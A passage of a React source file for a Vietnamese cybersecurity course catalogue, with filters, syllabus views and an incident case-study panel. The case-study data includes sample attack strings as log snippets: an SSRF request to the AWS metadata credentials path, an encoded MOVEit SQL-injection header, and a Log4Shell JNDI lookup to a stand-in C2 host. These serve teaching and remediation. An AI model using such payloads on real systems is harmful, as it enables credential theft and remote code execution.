import { useState, useEffect, useMemo, lazy, Suspense } from "react"
import { Link, useNavigate, useSearchParams } from "react-router-dom"
import {
  Search,
  CheckCircle2,
  Clock,
  Award,
  Layers,
  ChevronDown,
  ChevronUp,
  ArrowRight,
  Terminal,
  Check,
  AlertTriangle,
  RotateCcw,
  Play,
  BookOpen,
  FileText,
  Compass,
  ShieldCheck,
} from "lucide-react"
import { Badge, Button } from "../../components/common"
import useLearningStore from "../../stores/useLearningStore"
import useNotificationStore from "../../stores/useNotificationStore"
import useAuth from "../../hooks/useAuth"

const CourseSyllabusDrawer = lazy(() =>
  import("./components/CourseSyllabusDrawer").then((m) => ({ default: m.CourseSyllabusDrawer }))
)

const CATEGORY_DEFS = [
  { id: "all", label: "Tất cả Học phần" },
  { id: "web", label: "Web & OWASP" },
  { id: "defensive", label: "SOC & Mật mã" },
  { id: "network", label: "Pháp chứng Mạng" },
  { id: "cloud", label: "Cloud & Kubernetes" },
  { id: "reverse", label: "Nhị phân & Reverse" },
]

const EMPTY_COURSES = []

// Hồ sơ sự cố an ninh mạng thực tế (Real-World Incident Case Studies)
const REAL_WORLD_CASE_STUDIES = [
  {
    id: "cs-1",
    tag: "Cloud / SSRF",
    cve: "AWS-IMDS-SSRF",
    victim: "Sự cố rò rỉ dữ liệu Capital One (106 triệu hồ sơ)",
    attackVector: "Server-Side Request Forgery qua Reverse Proxy WAF",
    impact:
      "Truy vấn địa chỉ link-local 169.254.169.254 để trích xuất khóa IAM Role tạm thời và tải xuống dữ liệu từ hơn 700 S3 buckets.",
    rootCause:
      "Máy chủ proxy cho phép chuyển tiếp URL tùy ý từ đầu vào người dùng tới dịch vụ metadata nội bộ mà không yêu cầu session token.",
    remediation:
      "Bắt buộc nâng cấp lên AWS IMDSv2 (yêu cầu HTTP PUT để cấp token phiên) và giới hạn network hop-limit = 1.",
    logSnippet:
      "GET /proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/waf-role HTTP/1.1",
  },
  {
    id: "cs-2",
    tag: "SQLi / Zero-Day",
    cve: "CVE-2023-34362",
    victim: "Chiến dịch khai thác MOVEit Transfer Enterprise",
    attackVector: "SQL Injection thông qua HTTP Request Header trong REST API",
    impact:
      "Chiến dịch tống tiền Cl0p khai thác lỗ hổng chưa được vá để trích xuất dữ liệu của hơn 2.000 tổ chức tài chính và chính phủ.",
    rootCause:
      "Ứng dụng giải mã header X-siLock-SessionInfo và nối trực tiếp chuỗi vào truy vấn SQL thay vì sử dụng tham số hóa.",
    remediation:
      "Áp dụng Prepared Statements bắt buộc trên toàn bộ tầng truy xuất dữ liệu và vô hiệu hóa các endpoint khách không xác thực.",
    logSnippet:
      "Headers: X-siLock-SessionInfo: eyJ1c2VyIjoiYWRtaW4nIFVOSU9OIFNFTEVDVCBudWxsLC4uLiJ9",
  },
  {
    id: "cs-3",
    tag: "RCE / Supply Chain",
    cve: "CVE-2021-44228",
    victim: "Apache Log4j (Log4Shell Remote Code Execution)",
    attackVector: "JNDI Lookup Injection trong User-Agent & HTTP Telemetry",
    impact:
      "Thực thi mã từ xa (RCE) trên hàng triệu dịch vụ Java doanh nghiệp chỉ bằng một chuỗi nhật ký độc hại.",
    rootCause:
      "Thư viện ghi log mặc định phân giải biểu thức ${jndi:ldap://...} bên trong dữ liệu chưa được kiểm chứng.",
    remediation:
      "Nâng cấp Log4j 2.17.1+, thiết lập log4j2.formatMsgNoLookups=true và chặn lưu lượng egress LDAP/RMI tại tường lửa.",
    logSnippet: "User-Agent: ${jndi:ldap://adversary-c2.internal/Exploit.class}",
  },
]

export function Learning() {
  const navigate = useNavigate()
  const {
    getCourseProgress,
    isLessonUnlocked,
    toggleLesson,
    launchLessonLab,
    fetchCoursesFromApi,
    fetchUserEnrollments,
    fetchCourseDetails,
  } = useLearningStore.getState()
  const { user, isAuthenticated, isInitializing } = useAuth()
  const audience = isAuthenticated ? JSON.stringify([user?.id, user?.role, user?.roles]) : "guest"
  const catalogReady = useLearningStore(s => s.catalogAudience === audience) && !isInitializing
  const storedCourses = useLearningStore(s => s.courses)
  const courses = catalogReady ? storedCourses : EMPTY_COURSES
  const completedLessons = useLearningStore(s => s.completedLessons)
  const enrolledCourses = useLearningStore(s => s.enrolledCourses)
  const quizResults = useLearningStore(s => s.quizResults)
  const userXp = useLearningStore(s => s.userXp)

  useEffect(() => {
    if (!isInitializing) fetchCoursesFromApi(audience)
  }, [fetchCoursesFromApi, audience, isInitializing])

  useEffect(() => {
    if (catalogReady && isAuthenticated) {
      fetchUserEnrollments()
    }
  }, [catalogReady, isAuthenticated, fetchUserEnrollments])

  const [activeCategory, setActiveCategory] = useState("all")
  const [searchQuery, setSearchQuery] = useState("")
  const [selectedDifficulty, setSelectedDifficulty] = useState("all")
  const [expandedSyllabus, setExpandedSyllabus] = useState({ "mod-web201": true })
  const [activeCaseStudyIndex, setActiveCaseStudyIndex] = useState(0)

  // Daily Threat Drill state
  const [drillAnswer, setDrillAnswer] = useState(null)
  const [drillSubmitted, setDrillSubmitted] = useState(false)
  const [drawerCourse, setDrawerCourse] = useState(null)

  const [searchParams] = useSearchParams()
  useEffect(() => {
    const courseParam = searchParams.get("course")
    if (!courseParam) return
    const params = new URLSearchParams()
    params.set("course", courseParam)
    const lessonParam = searchParams.get("lesson")
    const tabParam = searchParams.get("tab")
    if (lessonParam) params.set("lesson", lessonParam)
    if (tabParam) params.set("tab", tabParam)
    navigate(`/learning/workspace?${params.toString()}`, { replace: true })
  }, [searchParams, navigate])

  const buildWorkspaceUrl = (mod, explicitLessonId) => {
    const params = new URLSearchParams()
    params.set("course", mod.id)
    let targetLessonId = explicitLessonId
    if (!targetLessonId && Array.isArray(mod.syllabus) && mod.syllabus.length > 0) {
      const completed = completedLessons[mod.id] || []
      const firstIncomplete = mod.syllabus.find((s) => !completed.includes(s.id))
      targetLessonId = (firstIncomplete || mod.syllabus[0]).id
    }
    if (targetLessonId) params.set("lesson", targetLessonId)
    return `/learning/workspace?${params.toString()}`
  }

  const handleOpenWorkspace = (mod, explicitLessonId) => {
    if (explicitLessonId && Array.isArray(mod.syllabus)) {
      const idx = mod.syllabus.findIndex((s) => s.id === explicitLessonId)
      if (idx > 0 && !isLessonUnlocked(mod.id, idx)) {
        const prevLesson = mod.syllabus[idx - 1]
        useNotificationStore.getState().warning(
          "Bài học đang bị khóa (Yêu cầu tiên quyết)",
          `Vui lòng hoàn thành bài học trước: "${prevLesson?.title || "Bài trước"}" để mở khóa bài học này.`
        )
        return
      }
    }
    navigate(buildWorkspaceUrl(mod, explicitLessonId))
  }

  const categoriesWithCounts = useMemo(() => {
    return CATEGORY_DEFS.map((cat) => ({
      ...cat,
      count:
        cat.id === "all"
          ? courses.length
          : courses.filter((c) => c.category === cat.id).length,
    }))
  }, [courses])

  const totalLabsCount = useMemo(() => {
    return courses.reduce((acc, c) => acc + (c.labsCount || 0), 0)
  }, [courses])

  const toggleSyllabus = (modId) => {
    const nextExpanded = !expandedSyllabus[modId]
    setExpandedSyllabus((prev) => ({
      ...prev,
      [modId]: nextExpanded,
    }))
    if (nextExpanded) {
      fetchCourseDetails(modId)
    }
  }

  const handleOpenDrawer = (mod) => {
    setDrawerCourse(mod)
    fetchCourseDetails(mod.id)
  }

  const activeDrawerCourse = useMemo(
    () => (drawerCourse ? courses.find((c) => c.id === drawerCourse.id) : null),
    [courses, drawerCourse]
  )

  const filteredModules = courses.filter((mod) => {
    const matchesCategory = activeCategory === "all" || mod.category === activeCategory
    const matchesDifficulty =
      selectedDifficulty === "all" ||
      (mod.difficultyKey &&
        mod.difficultyKey.toLowerCase() === selectedDifficulty.toLowerCase()) ||
      mod.difficulty.toLowerCase() === selectedDifficulty.toLowerCase()

    const q = searchQuery.trim().toLowerCase()
    const matchesSearch =
      !q ||
      mod.title.toLowerCase().includes(q) ||
      mod.code.toLowerCase().includes(q) ||
      mod.description.toLowerCase().includes(q) ||
      (mod.cert || "").toLowerCase().includes(q) ||
      (mod.rfc || "").toLowerCase().includes(q)

    return matchesCategory && matchesDifficulty && matchesSearch
  })

  const handleDrillSubmit = (index) => {
    setDrillAnswer(index)
    setDrillSubmitted(true)
    if (index === 0) {
      useNotificationStore
        .getState()
        .success(
          "Chính xác! +150 XP Phân Tích Mối Đe Dọa",
          "Bạn đã nhận diện chính xác vector SSRF nhắm vào AWS Instance Metadata."
        )
    }
  }

  const handleDrillReset = () => {
    setDrillAnswer(null)
    setDrillSubmitted(false)
  }

  const currentCaseStudy = REAL_WORLD_CASE_STUDIES[activeCaseStudyIndex]

  return (
    <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-10 sm:py-12 space-y-10">
      {/* ====================================================================
          §01. SCHOLARLY CURRICULUM MONOGRAPH HEADER
         ==================================================================== */}
      <section className="rounded-2xl bg-t-surface border border-t-border p-6 sm:p-8 shadow-xs">
        <div className="flex flex-col lg:flex-row lg:items-center lg:justify-between gap-8">
          <div className="space-y-4 max-w-2xl">
            <div className="flex items-center gap-2.5 flex-wrap">
              <span className="font-mono-tech text-[11px] font-semibold px-2.5 py-1 rounded-md bg-t-surface-2 text-t-text-3 border border-t-border uppercase tracking-[0.08em]">
                §01 // CHƯƠNG TRÌNH ĐÀO TẠO CHUYÊN KHẢO
              </span>
              <span className="font-mono-tech text-[11px] font-medium px-2.5 py-1 rounded-md bg-t-accent-bg text-t-accent border border-t-accent/25">
                {courses.length} HỌC PHẦN CHUẨN HÓA
              </span>
              <span className="font-mono-tech text-[11px] text-t-text-3 hidden sm:inline">
                MITRE ATT&amp;CK · NIST SP 800-181
              </span>
            </div>

            <h1 className="page-title">
              Giáo trình An ninh mạng Thực nghiệm &amp;{" "}
              <em className="italic font-normal text-t-accent">
                Giải phẫu Lỗ hổng
              </em>
            </h1>

            <p className="text-sm sm:text-[15px] text-t-text-3 leading-[1.7] font-sans">
              Mỗi học phần kết hợp lý thuyết hình thức (RFC, CWE, MITRE ATT&amp;CK), phòng mô phỏng cơ chế tương tác trên trình duyệt, đối chiếu bản vá mã nguồn và bảo vệ đồ án Capstone theo Rubric NIST NICE.
            </p>

            <div className="flex flex-wrap items-center gap-3 pt-1">
              <Link
                to="/learning-paths"
                className="inline-flex items-center gap-2 px-4 py-2 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text border border-t-border font-sans font-semibold text-xs whitespace-nowrap transition-colors"
              >
                <Compass className="w-3.5 h-3.5 text-t-accent" />
                <span>Xem Lộ Trình Học Thuật</span>
              </Link>
              <Link
                to="/workbench"
                className="inline-flex items-center gap-2 px-4 py-2 rounded-lg bg-t-surface hover:bg-t-hover dark:bg-t-bg text-t-text-3 border border-t-border font-sans font-semibold text-xs whitespace-nowrap transition-colors"
              >
                <Terminal className="w-3.5 h-3.5 text-t-accent" />
                <span>Mở AI Research Workbench</span>
              </Link>
            </div>
          </div>

          {/* Academic Telemetry Ledger */}
          <div className="grid grid-cols-2 gap-3 p-4 rounded-xl bg-t-bg border border-t-border shrink-0 w-full lg:w-auto lg:min-w-[290px]">
            <div className="p-3 rounded-lg bg-t-surface border border-t-border">
              <span className="text-[10px] font-mono-tech font-medium text-t-text-3 uppercase block">
                Nghiên Cứu Viên
              </span>
              <span className="text-lg font-mono-tech font-bold text-t-text mt-0.5 block">
                14,820
              </span>
            </div>
            <div className="p-3 rounded-lg bg-t-surface border border-t-border">
              <span className="text-[10px] font-mono-tech font-medium text-t-text-3 uppercase block">
                Bài Lab Tích Hợp
              </span>
              <span className="text-lg font-mono-tech font-bold text-t-accent mt-0.5 block">
                {catalogReady ? totalLabsCount : "…"} Labs
              </span>
            </div>
            <div className="p-3 rounded-lg bg-t-surface border border-t-border">
              <span className="text-[10px] font-mono-tech font-medium text-t-text-3 uppercase block">
                Điểm Tích Lũy XP
              </span>
              <span className="text-lg font-mono-tech font-bold text-t-warn mt-0.5 block">
                {userXp} XP
              </span>
            </div>
            <div className="p-3 rounded-lg bg-t-surface border border-t-border">
              <span className="text-[10px] font-mono-tech font-medium text-t-text-3 uppercase block">
                Chuẩn Thẩm Định
              </span>
              <span className="text-sm font-mono-tech font-bold text-t-text mt-1 block">
                NIST · Bloom
              </span>
            </div>
          </div>
        </div>
      </section>

      {/* ====================================================================
          §02. DOMAIN FILTERS ON 1 CLEAN ROW + SEARCH & DIFFICULTY BAR
         ==================================================================== */}
      <div className="space-y-4">
        {/* Domain Filters: clean flex-wrap */}
        <div
          role="tablist"
          aria-label="Lọc học phần theo lĩnh vực"
          className="flex items-center flex-wrap gap-2"
        >
          {categoriesWithCounts.map((cat) => {
            const isActive = activeCategory === cat.id
            return (
              <button
                key={cat.id}
                type="button"
                role="tab"
                aria-selected={isActive}
                onClick={() => setActiveCategory(cat.id)}
                className={`px-3.5 py-2 rounded-lg text-xs font-medium whitespace-nowrap shrink-0 transition-colors cursor-pointer inline-flex items-center gap-2 border ${
                  isActive
                    ? "bg-t-accent text-white border-t-accent font-semibold"
                    : "bg-t-surface hover:bg-t-hover text-t-text-3 border-t-border"
                }`}
              >
                <span>{cat.label}</span>
                <span
                  className={`text-[10px] px-1.5 py-0.5 rounded font-mono-tech ${
                    isActive
                      ? "bg-white/20 text-white"
                      : "bg-t-surface-2 text-t-text-3"
                  }`}
                >
                  {catalogReady ? cat.count : "…"}
                </span>
              </button>
            )
          })}
        </div>

        {/* Search & Difficulty Filter Toolbar */}
        <div className="flex flex-col sm:flex-row gap-3 items-stretch sm:items-center justify-between">
          <div className="relative flex-1 max-w-md">
            <label htmlFor="learning-catalog-search" className="sr-only">
              Tìm kiếm học phần theo mã, CVE, RFC hoặc chứng chỉ
            </label>
            <Search className="absolute left-3.5 top-1/2 -translate-y-1/2 h-4 w-4 text-t-text-3" />
            <input
              id="learning-catalog-search"
              name="learningSearch"
              type="text"
              value={searchQuery}
              onChange={(e) => setSearchQuery(e.target.value)}
              placeholder="Tìm mã học phần (WEB-201), RFC, CVE hoặc chứng chỉ..."
              className="w-full pl-10 pr-4 py-2.5 rounded-lg text-xs sm:text-sm bg-t-surface border border-t-border text-t-text placeholder:text-t-text-3 focus:outline-none focus:border-t-accent focus:ring-2 focus:ring-t-accent/15 transition-colors"
            />
          </div>

          <div className="flex items-center flex-wrap gap-1.5">
            <span className="text-[11px] text-t-text-3 font-mono-tech uppercase hidden sm:inline mr-1">
              Cấp độ:
            </span>
            {[
              { id: "all", label: "Tất Cả" },
              { id: "novice", label: "Cơ Bản" },
              { id: "intermediate", label: "Trung Cấp" },
              { id: "specialist", label: "Chuyên Gia" },
            ].map(({ id, label }) => (
              <button
                key={id}
                type="button"
                onClick={() => setSelectedDifficulty(id)}
                className={`px-3 py-1.5 rounded-lg text-xs font-mono-tech font-medium whitespace-nowrap shrink-0 transition-colors cursor-pointer border ${
                  selectedDifficulty === id
                    ? "bg-t-selected text-t-accent border-t-accent font-semibold"
                    : "bg-t-surface text-t-text-3 hover:bg-t-hover border-t-border"
                }`}
              >
                {label}
              </button>
            ))}
          </div>
        </div>
      </div>

      {/* ====================================================================
          §02 & §03. MAIN CURRICULUM LISTING + ACADEMIC SIDEBAR
         ==================================================================== */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
        {/* LEFT COLUMN: MODULE CARDS + CASE STUDIES DOSSIER (8 COLS) */}
        <div className="lg:col-span-8 space-y-6">
          <div className="flex items-center justify-between gap-2 flex-wrap">
            <h2 className="text-xs font-semibold font-mono-tech uppercase tracking-wider text-t-text-3 flex items-center gap-2">
              <BookOpen className="w-4 h-4 text-t-accent" />
              <span>§02 // DANH MỤC HỌC PHẦN {catalogReady && `(${filteredModules.length} HỌC PHẦN)`}</span>
            </h2>
            <span className="text-[11px] text-t-accent font-mono-tech font-medium">
              Chọn bài học để mở không gian mô phỏng &amp; thực hành
            </span>
          </div>

          {!catalogReady ? (
            <div
              aria-busy="true"
              aria-label="Đang tải danh mục khóa học"
              className="space-y-6 animate-pulse"
            >
              {[1, 2, 3].map((item) => (
                <div
                  key={item}
                  className="p-5 sm:p-6 rounded-xl bg-t-surface border border-t-border space-y-4 min-h-[248px]"
                >
                  <div className="flex items-center justify-between gap-2">
                    <div className="flex gap-2">
                      <div className="h-5 w-20 rounded bg-t-surface-2" />
                      <div className="h-5 w-24 rounded bg-t-surface-2" />
                      <div className="h-5 w-20 rounded bg-t-surface-2" />
                    </div>
                    <div className="h-4 w-24 rounded bg-t-surface-2" />
                  </div>
                  <div className="space-y-2">
                    <div className="h-6 w-3/4 rounded bg-t-surface-2" />
                    <div className="h-4 w-full rounded bg-t-surface-2" />
                    <div className="h-4 w-5/6 rounded bg-t-surface-2" />
                  </div>
                  <div className="pt-4 border-t border-t-border flex items-center justify-between gap-3">
                    <div className="h-4 w-44 rounded bg-t-surface-2" />
                    <div className="flex gap-2">
                      <div className="h-8 w-28 rounded-lg bg-t-surface-2" />
                      <div className="h-8 w-28 rounded-lg bg-t-surface-2" />
                    </div>
                  </div>
                </div>
              ))}
            </div>
          ) : filteredModules.length === 0 ? (
            <div className="p-12 text-center bg-t-surface rounded-xl border border-t-border space-y-3">
              <Search className="h-9 w-9 text-t-text-3 mx-auto" />
              <p className="text-sm font-medium text-t-text">
                Không tìm thấy học phần phù hợp với tiêu chí lọc hiện tại.
              </p>
              <Button
                variant="outline"
                size="sm"
                onClick={() => {
                  setActiveCategory("all")
                  setSelectedDifficulty("all")
                  setSearchQuery("")
                }}
              >
                Đặt lại bộ lọc
              </Button>
            </div>
          ) : (
            filteredModules.map((mod) => {
              const isExpanded = !!expandedSyllabus[mod.id]
              const isEnrolled = enrolledCourses.includes(mod.id)
              const progress = getCourseProgress(mod.id)
              const completedList = completedLessons[mod.id] || []

              return (
                <article
                  key={mod.id}
                  className="[content-visibility:auto] [contain-intrinsic-block-size:auto_22rem] p-5 sm:p-6 rounded-xl bg-t-surface border border-t-border hover:border-t-border-strong shadow-xs transition-colors relative overflow-hidden space-y-4"
                >
                  {isEnrolled && (
                    <div className="absolute top-0 left-0 right-0 h-0.5 bg-t-accent" />
                  )}

                  {/* Header Metadata Row */}
                  <div className="flex flex-wrap items-center justify-between gap-2.5">
                    <div className="flex items-center gap-2 flex-wrap">
                      <span className="px-2.5 py-0.5 rounded font-mono-tech text-xs font-semibold bg-t-accent-bg text-t-accent border border-t-accent/25">
                        {mod.code}
                      </span>

                      <Badge
                        variant={
                          mod.difficulty === "Cơ Bản" || mod.difficulty === "Novice"
                            ? "success"
                            : mod.difficulty === "Trung Cấp" || mod.difficulty === "Intermediate"
                            ? "primary"
                            : "warning"
                        }
                        size="sm"
                      >
                        {mod.difficulty}
                      </Badge>

                      <span className="text-[11px] font-mono-tech px-2 py-0.5 rounded bg-t-surface-2 text-t-text-3 border border-t-border">
                        {mod.cert}
                      </span>

                      <span className="text-[11px] font-mono-tech px-2 py-0.5 rounded bg-t-warn-bg text-t-warn border border-t-warn/25 hidden sm:inline-block">
                        MITRE: {mod.mitre}
                      </span>

                      <span className="text-[11px] font-mono-tech px-2 py-0.5 rounded bg-t-crit-bg text-t-crit border border-t-crit/25">
                        CVSS {mod.cvssBase}
                      </span>
                    </div>

                    <div className="flex items-center gap-3 text-xs font-mono-tech text-t-text-3">
                      <span className="flex items-center gap-1 text-t-accent font-semibold">
                        <Clock className="h-3.5 w-3.5" />
                        {mod.duration}
                      </span>
                      <span className="hidden sm:flex items-center gap-1">
                        <Layers className="h-3.5 w-3.5" />
                        {mod.lessonsCount} Bài giảng
                      </span>
                    </div>
                  </div>

                  {/* Title, Scholarly Standard & Description */}
                  <div className="space-y-2 min-w-0">
                    <h3 className="font-serif-editorial text-xl font-medium text-t-text leading-snug break-words">
                      <Link
                        to={buildWorkspaceUrl(mod)}
                        className="hover:text-t-accent-hover transition-colors focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent rounded"
                      >
                        {mod.title}
                      </Link>
                    </h3>
                    <p className="text-xs sm:text-sm text-t-text-3 leading-relaxed font-sans">
                      {mod.description}
                    </p>
                    {(mod.rfc || mod.bloomLevel) && (
                      <div className="flex flex-wrap items-center gap-2 pt-0.5 text-[11px] font-mono-tech text-t-text-3">
                        {mod.rfc && <span>Chuẩn tham chiếu: {mod.rfc}</span>}
                        {mod.rfc && mod.bloomLevel && <span aria-hidden="true">·</span>}
                        {mod.bloomLevel && <span>Bloom: {mod.bloomLevel}</span>}
                      </div>
                    )}
                  </div>

                  {/* Progress Bar */}
                  {isEnrolled && (
                    <div className="rounded-lg bg-t-bg p-3.5 border border-t-border space-y-1.5">
                      <div className="flex justify-between items-center text-xs font-mono-tech font-medium">
                        <span className="text-t-text-3">
                          TIẾN ĐỘ HOÀN THÀNH
                        </span>
                        <span className="text-t-accent font-semibold">
                          {progress}% ({completedList.length}/{mod.syllabus.length} bài)
                        </span>
                      </div>
                      <div className="w-full h-1.5 rounded-full bg-t-surface-2 overflow-hidden">
                        <div
                          className="h-full bg-t-accent rounded-full transition-all duration-300"
                          style={{ width: `${progress}%` }}
                        />
                      </div>
                    </div>
                  )}

                  {/* Action Bar */}
                  <div className="pt-3 flex flex-col sm:flex-row sm:items-center sm:justify-between gap-3 border-t border-t-border">
                    <button
                      type="button"
                      onClick={() => toggleSyllabus(mod.id)}
                      className="inline-flex items-center gap-1.5 text-xs font-semibold text-t-accent hover:underline cursor-pointer self-start sm:self-auto font-mono-tech"
                    >
                      {isExpanded ? (
                        <>
                          <ChevronUp className="h-4 w-4" />
                          <span>Thu gọn đề cương</span>
                        </>
                      ) : (
                        <>
                          <ChevronDown className="h-4 w-4" />
                          <span>
                            Xem chi tiết {mod.lessonsCount} Bài học &amp; {mod.labsCount} Labs
                          </span>
                        </>
                      )}
                    </button>

                    <div className="flex items-center gap-2 flex-wrap">
                      <button
                        type="button"
                        onClick={() => handleOpenDrawer(mod)}
                        className="px-3 py-1.5 rounded-lg bg-t-surface-2 hover:bg-t-hover text-t-text font-mono-tech text-xs font-medium transition-colors cursor-pointer border border-t-border whitespace-nowrap"
                      >
                        Đề cương &amp; Capstone
                      </button>

                      <button
                        type="button"
                        onClick={() => launchLessonLab(mod.labId)}
                        className="px-3 py-1.5 rounded-lg bg-t-surface hover:bg-t-hover dark:bg-t-bg text-t-accent font-mono-tech text-xs font-medium inline-flex items-center gap-1.5 transition-colors cursor-pointer border border-t-accent/25 dark:border-t-accent/30 whitespace-nowrap"
                      >
                        <Terminal className="h-3.5 w-3.5" />
                        <span>Sandbox Lab</span>
                      </button>

                      <button
                        type="button"
                        onClick={() => handleOpenWorkspace(mod)}
                        className="px-4 py-1.5 rounded-lg bg-t-accent hover:bg-t-accent-hover text-white font-semibold text-xs inline-flex items-center gap-1.5 transition-colors cursor-pointer whitespace-nowrap focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
                      >
                        <Play className="h-3.5 w-3.5 fill-current" />
                        <span>
                          {progress === 100
                            ? "Ôn Tập Học Phần"
                            : progress > 0
                            ? "Tiếp Tục Bài Học"
                            : "Vào Học Ngay"}
                        </span>
                      </button>
                    </div>
                  </div>

                  {/* Expandable Syllabus Accordion */}
                  {isExpanded && (
                    <div className="pt-3 border-t border-t-border space-y-2">
                      <div className="flex items-center justify-between text-[11px] font-mono-tech text-t-text-3 uppercase tracking-wider">
                        <span>DANH SÁCH BÀI GIẢNG &amp; MÔ PHỎNG</span>
                        <span className="text-t-accent font-medium">
                          Bấm để mở không gian học
                        </span>
                      </div>

                      <div className="space-y-1.5">
                        {mod.syllabus.map((lesson, idx) => {
                          const isLessonDone = completedList.includes(lesson.id)

                          return (
                            <div
                              key={lesson.id}
                              className={`p-3 rounded-lg flex items-center justify-between text-xs transition-colors border ${
                                isLessonDone
                                  ? "bg-t-ok-bg border-t-ok/25"
                                  : "bg-t-bg hover:bg-t-hover border-t-border"
                              }`}
                            >
                              <div className="flex items-center gap-3 flex-1 min-w-0">
                                <button
                                  type="button"
                                  onClick={(e) => {
                                    e.stopPropagation()
                                    toggleLesson(mod.id, lesson.id)
                                  }}
                                  aria-label={
                                    isLessonDone
                                      ? `Đánh dấu chưa hoàn thành ${lesson.title}`
                                      : `Đánh dấu đã hoàn thành ${lesson.title}`
                                  }
                                  className={`w-4 h-4 rounded-full flex items-center justify-center shrink-0 transition-colors cursor-pointer ${
                                    isLessonDone
                                      ? "bg-t-ok text-white"
                                      : "border border-t-border-strong dark:border-t-border text-transparent hover:border-t-accent-hover hover:text-t-accent-hover"
                                  }`}
                                  title={
                                    isLessonDone
                                      ? "Đánh dấu chưa học"
                                      : "Đánh dấu đã hoàn thành"
                                  }
                                >
                                  <CheckCircle2 className="h-3.5 w-3.5" />
                                </button>

                                <button
                                  type="button"
                                  onClick={() => handleOpenWorkspace(mod, lesson.id)}
                                  className="cursor-pointer flex-1 min-w-0 text-left focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent rounded"
                                >
                                  <div className="flex items-center gap-2 min-w-0">
                                    <span className="font-mono-tech text-[10px] text-t-accent font-semibold shrink-0">
                                      Bài {String(idx + 1).padStart(2, "0")}
                                    </span>
                                    <span
                                      className={`font-medium truncate ${
                                        isLessonDone
                                          ? "line-through text-t-text-3"
                                          : "text-t-text hover:text-t-accent-hover"
                                      }`}
                                    >
                                      {lesson.title}
                                    </span>
                                  </div>
                                </button>
                              </div>

                              <div className="flex items-center gap-3 shrink-0 ml-3 font-mono-tech text-[11px] text-t-text-3">
                                {quizResults?.[`${mod.id}:${lesson.id}`] && (
                                  <span
                                    className={`text-[10px] px-1.5 py-0.5 rounded border ${
                                      quizResults[`${mod.id}:${lesson.id}`].bestScore >= 80
                                        ? "bg-t-ok-bg text-t-ok border-t-ok/25"
                                        : "bg-t-warn-bg text-t-warn border-t-warn/25"
                                    }`}
                                  >
                                    Quiz: {quizResults[`${mod.id}:${lesson.id}`].bestScore}/100
                                  </span>
                                )}
                                {lesson.bloomLevel && (
                                  <span className="hidden md:inline text-[10px] px-1.5 py-0.5 rounded bg-t-surface border border-t-border">
                                    {lesson.bloomLevel}
                                  </span>
                                )}
                                <span>{lesson.duration}</span>
                                <button
                                  type="button"
                                  onClick={() => handleOpenWorkspace(mod, lesson.id)}
                                  aria-label={`Mở bài học ${lesson.title}`}
                                  className="p-1 rounded text-t-text-3 hover:text-t-accent-hover transition-colors cursor-pointer focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-t-accent"
                                  title="Mở bài học"
                                >
                                  <ArrowRight className="h-3.5 w-3.5" />
                                </button>
                              </div>
                            </div>
                          )
                        })}
                      </div>
                    </div>
                  )}
                </article>
              )
            })
          )}

          {/* ====================================================================
              §03. REAL-WORLD INCIDENT CASE STUDIES DOSSIER
             ==================================================================== */}
          <section className="[content-visibility:auto] [contain-intrinsic-block-size:auto_28rem] p-6 rounded-xl bg-t-surface border border-t-border shadow-xs space-y-5">
            <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-3 pb-4 border-b border-t-border">
              <div className="flex items-center gap-3">
                <div className="p-2 rounded-lg bg-t-surface-2 text-t-accent border border-t-border">
                  <FileText className="h-4 w-4" />
                </div>
                <div>
                  <span className="text-[10px] font-mono-tech font-semibold uppercase tracking-wider text-t-text-3 block">
                    §03 // HỒ SƠ NGHIÊN CỨU TÌNH HUỐNG
                  </span>
                  <h3 className="font-serif-editorial text-lg font-medium text-t-text">
                    Hồ Sơ Sự Cố An Ninh Mạng Thực Tế (Case Studies)
                  </h3>
                </div>
              </div>

              {/* Case Study Selection Tabs */}
              <div className="flex items-center flex-wrap gap-1.5">
                {REAL_WORLD_CASE_STUDIES.map((cs, idx) => (
                  <button
                    key={cs.id}
                    type="button"
                    onClick={() => setActiveCaseStudyIndex(idx)}
                    className={`px-3 py-1.5 rounded-lg text-xs font-mono-tech font-semibold transition-colors cursor-pointer whitespace-nowrap shrink-0 border ${
                      activeCaseStudyIndex === idx
                        ? "bg-t-accent text-white border-t-accent"
                        : "bg-t-surface-2 text-t-text-3 border-t-border hover:text-t-text"
                    }`}
                  >
                    {cs.tag}
                  </button>
                ))}
              </div>
            </div>

            <div className="space-y-4">
              <div className="flex items-center justify-between flex-wrap gap-2">
                <div className="flex items-center gap-2.5 flex-wrap">
                  <span className="font-mono-tech text-xs font-semibold px-2.5 py-0.5 rounded bg-t-crit-bg text-t-crit border border-t-crit/25">
                    {currentCaseStudy.cve}
                  </span>
                  <span className="font-serif-editorial font-medium text-base text-t-text">
                    {currentCaseStudy.victim}
                  </span>
                </div>
                <span className="text-[11px] font-mono-tech text-t-text-3">
                  Phân tích nguyên nhân gốc rễ
                </span>
              </div>

              <div className="grid grid-cols-1 md:grid-cols-2 gap-3.5 text-xs">
                <div className="p-3.5 rounded-lg bg-t-bg border border-t-border space-y-1.5">
                  <span className="text-[10px] font-mono-tech font-semibold text-t-crit uppercase block">
                    Vector Tấn Công &amp; Tác Động
                  </span>
                  <p className="font-semibold text-t-text">
                    {currentCaseStudy.attackVector}
                  </p>
                  <p className="text-t-text-3 text-xs leading-relaxed">
                    {currentCaseStudy.impact}
                  </p>
                </div>

                <div className="p-3.5 rounded-lg bg-t-bg border border-t-border space-y-1.5">
                  <span className="text-[10px] font-mono-tech font-semibold text-t-ok uppercase block">
                    Nguyên Nhân Gốc Rễ &amp; Bản Vá Phòng Thủ
                  </span>
                  <p className="text-t-text-3 text-xs leading-relaxed">
                    <strong className="text-t-text">Nguyên nhân:</strong>{" "}
                    {currentCaseStudy.rootCause}
                  </p>
                  <p className="text-t-text-3 text-xs leading-relaxed">
                    <strong className="text-t-text">Khắc phục:</strong>{" "}
                    {currentCaseStudy.remediation}
                  </p>
                </div>
              </div>

              {/* Telemetry Log Block */}
              <div className="p-3.5 rounded-lg bg-t-terminal-bg border border-t-border font-mono-tech text-xs text-t-ok overflow-x-auto">
